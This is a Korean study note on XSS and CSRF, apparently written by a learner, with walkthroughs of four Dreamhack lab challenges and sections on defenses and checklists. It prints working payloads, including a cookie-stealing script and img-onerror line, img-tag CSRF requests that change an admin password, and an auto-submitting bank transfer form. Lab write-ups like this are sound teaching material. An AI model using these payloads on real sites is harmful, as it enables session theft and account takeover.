# XSS와 CSRF (+ 드림핵 xss-1, xss-2, csrf-1, csrf-2 풀이)

> 한 줄 요약: 브라우저는 그 사이트의 쿠키를 요청마다 자동으로 붙인다. XSS는 남의 브라우저에서 **내 코드를 실행**시키는 것이고, CSRF는 남의 브라우저가 **내가 고른 요청을 보내게** 만드는 것이다.

| | XSS | CSRF |
|---|---|---|
| 피해자 브라우저에서 일어나는 일 | 공격자의 JS가 실행됨 | 공격자가 고른 요청이 전송됨 |
| 응답을 읽을 수 있나 | 읽을 수 있다 (같은 출처에서 실행) | 못 읽는다. 요청만 보내고 끝 |
| 노리는 것 | 쿠키 탈취, 화면 조작, 무엇이든 | 상태를 바꾸는 기능 (비번 변경, 송금, 삭제) |
| 스크립트 필요 | 필요 | 불필요 (`<img src>`로 충분) |
| 대표 방어 | 출력 이스케이프, CSP, HttpOnly | CSRF 토큰, SameSite, 재인증 |

---

## 핵심 개념: 세 단계로 한 장 요약

| 단계 | 한 줄 |
|---|---|
| 1. XSS | 브라우저는 `<`를 **명령의 시작**으로 읽는다. 내 입력이 그대로 HTML에 들어가면 코드가 된다. 이스케이프는 특수 문자를 글자로 바꿔서 막는다 |
| 2. DOM XSS (xss-2) | 입력이 서버를 **안 거치고** 주소창 → 페이지의 JS → `innerHTML`로 들어간다. 끼워 넣은 `<script>`는 실행 안 되지만 `<img onerror>`는 된다 |
| 3. CSRF | 코드 실행 없이 봇에게 **요청 심부름**을 보낸다. 쿠키·IP가 자동으로 실려서 서버가 믿는다. 막으려면 **공격자가 모르는 값**을 요청에 넣게 한다 |

> **모든 취약점의 공통 원리:** 내가 넣은 값이 **아무 확인 없이 중요한 곳에** 닿으면 그게 취약점이다.
> 화면에 닿으면 XSS, 상태를 바꾸는 기능에 닿으면 CSRF, DB 쿼리에 닿으면 SQL Injection.

### 1단계: 왜 글자가 코드가 되나
- 서버가 보내는 건 **글자 덩어리(HTML)**. 브라우저는 위에서부터 읽다가 `<`를 만나면 명령으로 해석한다.
  - `hello` → 글자 / `<b>hello</b>` → 굵게 명령 / `<script>...</script>` → 코드 실행 명령
- xss-1 서버는 내 입력을 **아무것도 안 바꾸고 그대로** 응답 → 내가 명령을 써 보내면 실행된다.
- **이스케이프 = 단어가 아니라 특수 문자를 바꾸는 것**

  | 원래 | 바뀐 표기 |
  |---|---|
  | `<` | `&lt;` |
  | `>` | `&gt;` |
  | `"` | `&quot;` |
  | `'` | `&#39;` |
  | `&` | `&amp;` |

  브라우저는 `&lt;`를 `<` **모양으로 그리기만** 하고 태그로 읽지 않는다. 문자를 바꾸니 모든 태그가 한 번에 무력화된다.
  공격자가 `&lt;script&gt;`를 직접 넣어도 `&`가 `&amp;`로 바뀌어서 글자로 남는다.
- **이스케이프가 뚫리는 건 대부분 문자 때문이 아니라 "들어간 자리" 때문**
  - 따옴표 없는 속성: `<img src={{ x }}>`에 `x onerror=alert(1)` → 특수 문자가 없어 그대로 통과, 띄어쓰기로 새 속성이 생김
  - 링크 주소: `<a href="{{ url }}">`에 `javascript:alert(1)` → 특수 문자 없음, 누르면 실행
  - 결론: HTML 본문에선 이스케이프로 충분. **속성, URL, JS 코드 안**은 그 자리에 맞는 처리가 따로 필요

### 2단계: 서버 응답에 없는 입력이 어떻게 터지나
```
주소창의 ?param=내입력
   → 브라우저가 페이지 안의 JS를 실행
   → JS가 location.search(주소창)에서 param을 꺼냄
   → innerHTML로 페이지에 끼워 넣음   ← 여기서 터짐
```
- 서버는 늘 똑같은 `vuln.html`만 보낸다. 입력은 **브라우저 안에서만** 이동한다 → 서버 로그, 서버 필터로 안 잡힘.
- `innerHTML`로 끼워 넣은 **`<script>` 태그는 실행하지 않는다**는 브라우저 규칙이 있다.
- `<img src=x onerror="...">`는: ① 이미지를 불러오려고 함 → ② 없는 이미지라 에러 → ③ `onerror` 안의 코드 실행. 이건 막는 규칙이 없다.
- 즉 **"script 태그 실행"은 막혀 있고, "이벤트 핸들러 실행"은 안 막혀 있다.**

### 3단계: CSRF는 심부름
- 브라우저는 어떤 주소로 요청을 보낼 때 **그 사이트의 쿠키를 무조건 자동으로 붙인다.**
- `<img src="주소">`만 있으면 브라우저가 이미지를 가져오려고 **알아서 그 주소로 요청**한다. 코드가 필요 없다.
- 응답이 깨진 그림이어도 상관없다. **요청이 간 순간 서버에서는 일이 끝났다.**
- 그래서 필터가 `script`와 `on`을 다 막아도 CSRF는 산다. 필터는 "코드 실행"만 막았지 "요청 보내기"는 못 막았다.
- 비유: 창구 직원(서버)은 신분증(쿠키)만 보고 처리한다. 나는 admin에게 "이 신청서 좀 내 줘"라고 부탁만 하면 된다.
- **CSRF 방어의 핵심 한 줄:** 공격자가 **미리 알 수 없는 값**(현재 비번, CSRF 토큰)을 요청에 꼭 넣게 만든다. 요청을 완성할 수 없으면 심부름도 못 보낸다.

---

## 헷갈리면 안 되는 것

| 헷갈리는 생각 | 실제 |
|---|---|
| 이스케이프는 `<script>` 같은 **명령어를** 지우는 것 | `<` `>` `"` `'` `&` 같은 **특수 문자를** 글자 표기로 바꾸는 것 |
| 특수한 이스케이프 문자를 넣으면 뚫린다 | 이스케이프 자체는 안 뚫린다. **들어간 자리**(속성, URL, JS)가 다르면 뚫린다 |
| DOM XSS 입력은 서버가 준 값에서 온다 | **주소창(URL)**에서 온다. 서버를 아예 안 거친다 |
| xss-2에서 `<script>`가 안 되는 건 "innerHTML 때문" | 반쪽 답. innerHTML로 넣은 **script 태그는 실행 안 하는 규칙**이 있고, **이벤트 핸들러는** 그 규칙이 없다 |
| xss-1에서도 `<script>`가 안 될 수 있다 | 서버 응답에 그대로 들어가면 **반드시 실행**된다. 안 되는 건 `innerHTML`일 때 |
| XSS와 CSRF는 비슷한 것 | XSS = 남의 브라우저에서 **내 코드 실행**(응답·쿠키를 읽음). CSRF = 남의 브라우저가 **내 요청을 전송**(응답 못 읽음) |
| CSRF는 응답을 읽어야 한다 | **요청이 가기만** 하면 된다 |
| CSRF엔 스크립트가 필요하다 | `<img src>` 하나로 충분하다 |
| 필터가 script, on을 막으면 안전하다 | XSS만 막혔다. 태그가 남으면 CSRF는 된다 |
| HttpOnly면 XSS가 막힌다 | 쿠키 **읽기만** 막는다. CSRF는 쿠키를 읽지 않고 **붙여 보내게만** 하니 HttpOnly여도 된다 |
| 상태 변경을 POST로 바꾸면 CSRF가 막힌다 | 폼 자동 제출로 똑같이 보낼 수 있다. 진짜 방어는 **토큰, 재인증, SameSite** |
| GET이냐 POST냐가 취약점이다 | 값을 **어디에 넣느냐**(주소냐 바디냐)의 차이. 취약점은 "확인 없이 중요한 곳에 닿는 것" |
| "good"이 뜨면 성공 | 봇이 페이지를 열었다는 뜻뿐. `/memo`나 로그인으로 **직접 확인** |
| csrf-2 비번은 내가 쓴 그대로 | 필터를 거친다. `Moon77` → `mo*77` |

---

## 실전 체크리스트

### 코드를 받았을 때: 줄마다 색칠하기
코드를 한 줄씩 이해하려 하지 말고, 줄의 **역할**만 표시한다.

| 색 | 역할 | 찾을 키워드 |
|---|---|---|
| 파랑 | **입력**: 내가 조작하는 값 | `request.args` (GET, 주소), `request.form` (POST, 바디), `request.cookies`, `location.search` |
| 노랑 | **검사**: 무엇을 확인하나 | `if`, `session`, `remote_addr`, 필터, `abort` |
| 보라 | **동작**: 무슨 일이 일어나나 | `return`, `innerHTML`, `document.write`, `execute`, `users[...] =` 같은 대입 |
| 빨강 점선 | **빠진 검사** = 취약점 | 파랑에서 보라로 가는 길에 **없는** 확인 |

**위험 신호 두 개:**
- 파랑 → 보라 `return`/`innerHTML`, 사이에 노랑 없음 → **XSS**
- GET 라우트 + 상태를 바꾸는 보라 + 쿠키(또는 IP)만 보는 노랑 → **CSRF**

**코드를 열면 이 순서로:**
1. 플래그(또는 지켜야 할 것)가 어디 있나: 쿠키? DB? 로그인 후 페이지? 내부 전용 주소?
2. 관리자(봇)만 가진 게 뭔가: 쿠키, 세션, IP
3. 내 입력은 어디로 가나 (sink)
4. 무엇이 막혀 있고 무엇이 안 막혀 있나 (필터)
5. 결과를 내 손에 쥐는 길: 쿠키 빼내기(XSS) / 기능 부르게 하기(CSRF) / 결과를 어디서 볼까

### XSS 확인
- [ ] 입력이 화면에 다시 찍히는 곳을 모두 찾았다
- [ ] `<b>x</b>`를 넣어 굵게 보이는지 → 보이면 HTML 주입
- [ ] sink 확인: 서버 응답에 그대로? `innerHTML`? 템플릿 `{{ }}`? `|safe`?
- [ ] `innerHTML`이면 `<script>` 말고 `<img src=x onerror=...>`
- [ ] 들어간 **자리** 확인: 본문 / 따옴표 없는 속성 / `href` / JS 문자열 안
- [ ] 쿠키에 HttpOnly가 있나 (있으면 쿠키 탈취 대신 다른 영향 증명)
- [ ] 필터 확인: 대소문자(`lower()` 먼저인가), 지우기(`""`)인가 바꾸기(`*`)인가, 막힌 단어가 다른 단어를 깨뜨리나(`on` → `location`)
- [ ] 결과를 볼 **유출 경로**가 있나 (`/memo` 같은 보관함, 실전은 내 서버)
- [ ] `encodeURIComponent`로 쿠키를 감쌌다

### CSRF 확인
- [ ] 상태를 바꾸는 기능 목록: 비번·이메일 변경, 송금, 삭제, 권한 부여
- [ ] 각 기능이 **무엇으로만** 인증하나: 쿠키? IP? → 그것만이면 의심
- [ ] GET으로 상태가 바뀌나 → `<img>` 하나로 끝
- [ ] 요청에 **공격자가 모르는 값**이 있나: 현재 비번, CSRF 토큰 → 없으면 취약
- [ ] 쿠키 `SameSite` 속성 확인 (단, 같은 사이트 안에 HTML을 심을 수 있으면 소용없음)
- [ ] 페이로드 경로는 **상대 경로**: 쿠키 도메인과 IP 검사가 맞아야 함
- [ ] 내가 정한 값(비번 등)도 필터를 거치는지 확인
- [ ] 같은 사이트에 XSS가 있으면 CSRF 토큰도 읽어 올 수 있다 → 둘을 함께 본다

### 직접 테스트할 때
- [ ] 주소창에서는 `+`가 **공백**으로 바뀐다 → `%2B`
- [ ] 따옴표: 바깥 `"`, 안쪽 `'`
- [ ] "good"/"성공" 메시지를 믿지 말고 **결과를 직접** 확인한다

---

# 상세 정리

## 1. 공통 배경

### 쿠키 인증
- 로그인하면 서버가 쿠키를 주고, 브라우저는 그 사이트로 가는 **모든 요청에 자동으로** 붙인다.
- 서버는 쿠키만 보고 누가 보낸 요청인지 믿는다. 요청을 **누가 의도했는지**는 모른다 → CSRF의 출발점.
- 쿠키를 **읽을 수 있으면** 그 사람 행세를 할 수 있다 → XSS로 쿠키를 훔치는 이유.

### SOP (동일 출처 정책)
- 출처 = 스킴 + 호스트 + 포트.
- 다른 출처의 응답이나 쿠키를 **읽는 것**은 막는다. 다른 출처로 **요청을 보내는 것**(img, form, 링크)은 막지 않는다.
- XSS는 피해자 사이트 **안에서** 실행돼서 SOP를 안에서 뚫는다. CSRF는 응답을 못 읽어도 요청만 가면 된다.

### 문제 속 봇 (네 문제 공통)
```python
def read_url(url, cookie):
    cookie.update({"domain": "127.0.0.1"})
    driver.get("http://127.0.0.1:8000/")   # 1. 사이트 열기 (쿠키를 심으려면 그 도메인에 있어야 함)
    driver.add_cookie(cookie)                # 2. 특별한 쿠키 심기
    driver.get(url)                          # 3. /vuln?param=내입력 열기
```
1. `/flag` 입력 칸에 param을 써서 POST한다 (입력 칸 앞에 `.../vuln?param=`이 이미 있으니 **값만** 넣는다).
2. 서버가 `urllib.parse.quote(param)`으로 인코딩한 주소를 만든다.
3. 서버 **안에서** 헤드리스 크롬(봇)이 뜬다. 봇의 IP는 `127.0.0.1`이다.
4. 봇이 쿠키를 심고 `/vuln`을 연다. 내 입력이 봇의 브라우저에서 해석된다.
5. 나는 봇의 화면을 볼 수 없다 → 봇 안에서 벌어진 일을 **내가 볼 수 있는 곳으로 옮기는 길**이 필요하다.

### `/memo` = 보관함
```python
memo_text = ""                       # 서버 전체가 공유하는 전역 변수
@app.route("/memo")
def memo():
    memo_text += request.args.get("memo", "") + "\n"
    return render_template("memo.html", memo=memo_text)   # {{ memo }} → 이스케이프됨, 취약점 아님
```
봇이 `/memo?memo=무언가`를 열면 저장되고, 나중에 내가 `/memo`에서 읽는다. 실전에선 공격자 **자기 서버**로 보낸다.

### "good" ≠ 성공
`good`은 봇이 에러 없이 페이지를 열었다는 뜻뿐이다. 아무 글자나 넣어도 뜬다. 성공은 `/memo`나 로그인으로 **직접** 확인한다.

---

## 2. XSS

입력을 HTML/JS에 넣으면서 이스케이프를 빼먹어서, 데이터가 코드로 실행되는 취약점.

| 종류 | 입력이 머무는 곳 | 오늘 문제 |
|---|---|---|
| Stored | 서버 DB. 보는 사람 전원이 당함 | 없음 |
| Reflected | 요청 → **서버 응답에 그대로 반사** | xss-1 |
| DOM-based | 서버 응답엔 없음. **브라우저 JS**가 URL에서 꺼내 페이지에 넣음 | xss-2 |

### sink (입력이 도착하는 곳)가 페이로드를 정한다
| sink | `<script>` 실행 |
|---|---|
| 서버가 응답에 그대로 (`return param`) | 실행됨 |
| `element.innerHTML = 입력` | **실행 안 됨** (HTML 표준). 다른 태그와 이벤트 핸들러는 동작 |
| `document.write(입력)` | 실행됨 |
| `eval(입력)` | 이미 JS |
| Jinja `{{ 입력 }}` | 안전 (자동 이스케이프) |
| Jinja `{{ 입력 \| safe }}` | 실행됨 |

### 이벤트 핸들러
```html
<img src=x onerror="코드">   <!-- 이미지 로딩 실패 → onerror 실행. 범용 -->
<svg onload="코드">
```

### 쿠키 탈취 페이로드 부품
```js
location.href = '/memo?memo=' + encodeURIComponent(document.cookie)
```
- `document.cookie`: 현재 출처의 쿠키 (HttpOnly는 안 보임)
- `encodeURIComponent`: `&` `#` `+`가 URL에서 깨지지 않게
- `location.href = 주소`: 그 주소로 이동 = GET 요청 = 쿼리에 실린 쿠키가 서버에 도착
- 조용히 보내려면 `new Image().src = 주소`

### 방어
- 출력 이스케이프 (`|safe`, `Markup` 금지), `innerHTML` 대신 `textContent`
- CSP로 인라인 스크립트, 이벤트 핸들러 차단
- HttpOnly 쿠키: 막는 게 아니라 **피해를 줄이는** 장치
- 블랙리스트 필터는 약하다

---

## 3. 풀이: xss-1 (Reflected XSS)

**플래그 위치:** 봇 쿠키 `flag`
```python
check_xss(param, {"name": "flag", "value": FLAG.strip()})
```

**취약한 곳:**
```python
@app.route("/vuln")
def vuln():
    return request.args.get("param", "")   # 이스케이프 없이 그대로 응답 (text/html)
```
봇이 받는 응답 자체가 스크립트가 든 HTML → 처음 읽는 순간 실행. `add_cookie`에 `httpOnly`가 없어서 `document.cookie`로 읽힌다.

**페이로드:**
```html
<script>location.href='/memo?memo='+encodeURIComponent(document.cookie)</script>
```
(`<img src=x onerror="...">`도 통한다)

**흐름:** `/flag` 제출 → 봇이 쿠키 심고 `/vuln` 열기 → 스크립트 실행 → `/memo?memo=flag%3DDH%7B...%7D`로 이동 → 내가 `/memo`에서 확인

---

## 4. 풀이: xss-2 (DOM-based XSS)

**서버는 입력을 안 쓴다:**
```python
@app.route("/vuln")
def vuln():
    return render_template("vuln.html")
```

**취약한 곳 (`vuln.html`):**
```html
<div id='vuln'></div>
<script>
  var x = new URLSearchParams(location.search);
  document.getElementById('vuln').innerHTML = x.get('param');
</script>
```
`innerHTML`로 넣은 `<script>`는 실행되지 않는다. xss-1 페이로드를 넣으면 "good"은 뜨지만 `/memo`는 비어 있다.

**페이로드:**
```html
<img src=x onerror="location.href='/memo?memo='+encodeURIComponent(document.cookie)">
```
innerHTML 대입 → `<img>` 생성 → `x` 로딩 실패 → `onerror` 실행 → `/memo`로 이동.
따옴표: 속성값은 `"`, 안쪽 JS 문자열은 `'`.

| | xss-1 | xss-2 |
|---|---|---|
| 종류 | Reflected | DOM-based |
| sink | 서버 `return param` | 브라우저 `innerHTML` |
| 서버 응답에 페이로드 | 보임 | 안 보임 |
| `<script>` | 실행됨 | 실행 안 됨 |
| 통하는 페이로드 | `<script>`, `<img onerror>` | `<img onerror>` |

---

## 5. CSRF

로그인한 피해자의 브라우저가 피해자도 모르게 공격자가 고른 요청을 보내게 만드는 공격. 쿠키가 자동으로 붙으니 서버는 정상 요청으로 받는다.

**성립 조건:**
1. 쿠키(또는 IP 같은 "어디서 왔나")만으로 인증한다
2. 상태를 바꾸는 기능이 있다
3. 요청의 모든 값을 공격자가 미리 알 수 있다 (현재 비번, 토큰 같은 비밀 없음)

```html
<!-- GET: 이미지 태그만으로 요청이 간다. 응답이 이미지가 아니어도 요청은 이미 감 -->
<img src="https://bank.example/transfer?to=attacker&amount=1000">

<!-- POST: 폼 자동 제출 -->
<form action="https://bank.example/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

**방어:**
- CSRF 토큰 (공격자는 응답을 못 읽으니 토큰을 모름)
- SameSite 쿠키 (다른 사이트에서 시작된 요청엔 쿠키 안 붙임. 같은 사이트 안에 HTML을 심을 수 있으면 소용없음)
- 중요한 동작은 재인증 (현재 비번 다시 묻기)
- 상태 변경을 GET으로 하지 않기 (POST만으로는 방어가 아님)
- Origin / Referer 확인 (보조)
- XSS가 있으면 토큰도 읽어 오니 CSRF 방어가 무너진다

---

## 6. 풀이: csrf-1 (스크립트 없이 `<img>`로 관리자 기능 부르기)

**플래그를 내놓는 곳:**
```python
@app.route("/admin/notice_flag")
def admin_notice_flag():
    if request.remote_addr != "127.0.0.1":         # 서버 자신에게서 온 요청만
        return "Access Denied"
    if request.args.get("userid", "") != "admin":  # 사용자가 보낸 값으로 권한 판단
        return "Access Denied 2"
    memo_text += f"[Notice] flag is {FLAG}\n"
    return "Ok"
```
여기서 "신분증"은 쿠키가 아니라 **출발지 IP**다. 봇은 127.0.0.1에서 요청하니 통과한다.

**필터:**
```python
param = request.args.get("param", "").lower()
for _ in ["frame", "script", "on"]:
    param = param.replace(_, "*")
```
| 막히는 것 | 이유 |
|---|---|
| `<script>`, `<iframe>` | 단어가 `*`로 |
| 모든 이벤트 핸들러 | 전부 `on`으로 시작 |
| `location.href` | `location` 안에 `on` → `locati*` |
| 대소문자 섞기 | `.lower()`가 먼저 |
| `scrscriptipt` | `""`가 아니라 `*`로 바꿔서 `scr*ipt` |

스크립트는 못 돌리지만 태그(`<img>`)는 남는다. CSRF엔 그걸로 충분하다.

**페이로드:**
```html
<img src="/admin/notice_flag?userid=admin">
```
**흐름:** `/flag` 제출 → 봇이 `/vuln` 열기 → `<img>`가 127.0.0.1에서 `/admin/notice_flag?userid=admin` 요청 → memo에 플래그 기록 → 내가 `/memo` 확인

**주의:** `src`에 문제 서버의 외부 주소를 쓰면 `remote_addr`가 127.0.0.1이 아닐 수 있다. 상대 경로를 쓴다.

---

## 7. 풀이: csrf-2 (비번 변경 CSRF로 admin 계정 탈취)

**플래그 위치:** admin으로 로그인하면 메인 페이지에 `flag is DH{...}`. admin 비번이 곧 플래그라 모른다.

**봇은 admin이다:**
```python
session_id = os.urandom(16).hex()
session_storage[session_id] = 'admin'
check_csrf(param, {"name": "sessionid", "value": session_id})
```

**취약한 기능:**
```python
@app.route("/change_password")
def change_password():
    pw = request.args.get("pw", "")
    username = session_storage[request.cookies.get('sessionid')]
    users[username] = pw            # 쿠키만 보고, GET으로, 현재 비번도 토큰도 없이 변경
    return 'Done'
```

**페이로드:**
```html
<img src="/change_password?pw=hacked1234">
```
**흐름:** `/flag` 제출 → 봇이 admin 쿠키를 들고 `/change_password?pw=hacked1234` 요청 → admin 비번 변경 → 내가 `/login`에서 `admin` / `hacked1234` 로그인 → 메인 페이지에서 플래그 확인

**주의:**
- 비번도 필터를 거친다. 소문자로 바뀌고 `on`, `script`, `frame`이 `*`로 바뀐다. `Moon77` → `mo*77`. 소문자와 숫자만, 금지 단어 없이 정한다.
- 쿠키 도메인이 `127.0.0.1`이라 상대 경로를 써야 쿠키가 붙는다.

| | csrf-1 | csrf-2 |
|---|---|---|
| 봇의 "신분증" | 출발지 IP | admin 세션 쿠키 |
| 강제로 부르는 기능 | `/admin/notice_flag` | `/change_password` |
| 바뀌는 상태 | memo에 플래그 기록 | admin 비번 변경 |
| 플래그 얻는 법 | `/memo` 읽기 | admin 로그인 |
| 실전 피해 | 관리자 기능 악용 | 계정 탈취 (Account Takeover) |

---

함정과 실전 체크리스트는 이 문서 위쪽 "헷갈리면 안 되는 것", "실전 체크리스트"에 모아 두었다.
